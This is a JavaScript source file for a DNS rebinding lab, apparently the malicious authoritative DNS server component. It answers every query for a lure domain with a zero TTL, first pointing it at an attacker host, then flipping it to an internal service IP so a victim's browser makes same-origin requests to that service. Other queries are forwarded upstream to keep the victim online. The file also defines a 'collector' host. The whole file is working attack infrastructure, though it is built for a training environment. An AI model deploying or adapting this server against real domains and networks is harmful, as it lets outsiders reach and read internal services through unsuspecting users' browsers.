'use strict';

/*
 * Malicious authoritative DNS server for the DNS rebinding lab.
 * -----------------------------------------------------------------------------
 * This is the core of the attack. It is authoritative for `rebind.lab` and
 * answers with a TTL of 0, so the client is told never to cache the record.
 *
 * Rebind model: "auto-arm on first query" (no out-of-band control needed, which
 * is also how a real malicious resolver behaves).
 *
 *   - The first A query for `rebind.lab` starts the clock (armedAt = now) and is
 *     answered with the ATTACKER IP, so the lure page + exploit load.
 *   - For the first REBIND_AFTER seconds  -> ATTACKER IP
 *       (the exploit polls the same-origin URL; it still sees the attacker).
 *   - Then for INTERNAL_HOLD seconds      -> INTERNAL IP
 *       (the "rebind": same-origin fetches now hit the internal service).
 *   - After that it auto-resets, so the very next query starts a fresh cycle.
 *     Just reload the page to run the attack again.
 *
 * Every answer has TTL 0, so the browser is told never to cache it. Everything
 * that is NOT a lab name is forwarded to a real upstream resolver so the victim
 * container keeps normal connectivity.
 */

const dns2 = require('dns2');
const { Packet } = dns2;

const REBIND_HOST = (process.env.REBIND_HOST || 'rebind.lab').toLowerCase();
const ATTACKER_IP = process.env.ATTACKER_IP || '10.88.0.10';
const INTERNAL_IP = process.env.INTERNAL_IP || '10.88.0.20';
const COLLECTOR_IP = process.env.COLLECTOR_IP || '10.88.0.11';
const REBIND_AFTER = parseInt(process.env.REBIND_AFTER_SECONDS || '5', 10);
const INTERNAL_HOLD = parseInt(process.env.INTERNAL_HOLD_SECONDS || '12', 10);
const UPSTREAM_DNS = process.env.UPSTREAM_DNS || '1.1.1.1';

// Stable helper names, always resolving to the same container.
const STATIC_RECORDS = {
  'attacker.lab': ATTACKER_IP,
  'internal.lab': INTERNAL_IP,
  'collector.lab': COLLECTOR_IP,
};

// ---- rebind state ------------------------------------------------------------
let armedAt = 0; // epoch seconds when the current rebind cycle started

function now() {
  return Date.now() / 1000;
}

function currentPhase() {
  const elapsed = now() - armedAt;
  if (elapsed < REBIND_AFTER) return 'ATTACKER';
  if (elapsed < REBIND_AFTER + INTERNAL_HOLD) return 'INTERNAL';
  // window elapsed -> auto-reset, ready for the next run
  armedAt = 0;
  return 'ATTACKER';
}

function log(msg) {
  console.log(`[${new Date().toISOString()}] ${msg}`);
}

// ---- DNS server --------------------------------------------------------------
const upstream = dns2.UDPClient({ dns: UPSTREAM_DNS });

async function forward(name, type) {
  try {
    const result = await upstream(name, type);
    return result.answers || [];
  } catch (err) {
    log(`upstream error for ${name}: ${err.message}`);
    return [];
  }
}

const server = dns2.createServer({
  udp: true,
  handle: async (request, send) => {
    const response = Packet.createResponseFromRequest(request);
    const question = request.questions[0];
    if (!question) return send(response);

    const name = question.name.toLowerCase();
    const type = question.type;

    // Answer AAAA for lab names with NODATA so the browser uses the A record.
    if (type === Packet.TYPE.AAAA && (name === REBIND_HOST || STATIC_RECORDS[name])) {
      return send(response);
    }

    if (name === REBIND_HOST && type === Packet.TYPE.A) {
      // Auto-arm: the first query of a cycle starts the clock.
      if (!armedAt) {
        armedAt = now();
        log(`AUTO-ARM — ${REBIND_HOST} will flip to internal after ${REBIND_AFTER}s`);
      }
      const phase = currentPhase();
      const ip = phase === 'ATTACKER' ? ATTACKER_IP : INTERNAL_IP;
      response.answers.push({
        name,
        type: Packet.TYPE.A,
        class: Packet.CLASS.IN,
        ttl: 0, // never cache — essential for rebinding
        address: ip,
      });
      log(`A ${name} -> ${ip}  [phase=${phase}]`);
      return send(response);
    }

    if (STATIC_RECORDS[name] && type === Packet.TYPE.A) {
      response.answers.push({
        name,
        type: Packet.TYPE.A,
        class: Packet.CLASS.IN,
        ttl: 30,
        address: STATIC_RECORDS[name],
      });
      return send(response);
    }

    // Anything else: forward upstream so the victim has normal connectivity.
    response.answers = await forward(question.name, type);
    return send(response);
  },
});

server.on('listening', () => {
  log('Malicious DNS server listening on udp/53');
  log(`  rebind host  : ${REBIND_HOST}`);
  log(`  attacker IP  : ${ATTACKER_IP}`);
  log(`  internal IP  : ${INTERNAL_IP}`);
  log(`  rebind after : ${REBIND_AFTER}s, internal hold : ${INTERNAL_HOLD}s`);
});
server.on('error', (err) => log(`dns error: ${err.message}`));
server.listen({ udp: { port: 53, address: '0.0.0.0', type: 'udp4' } });
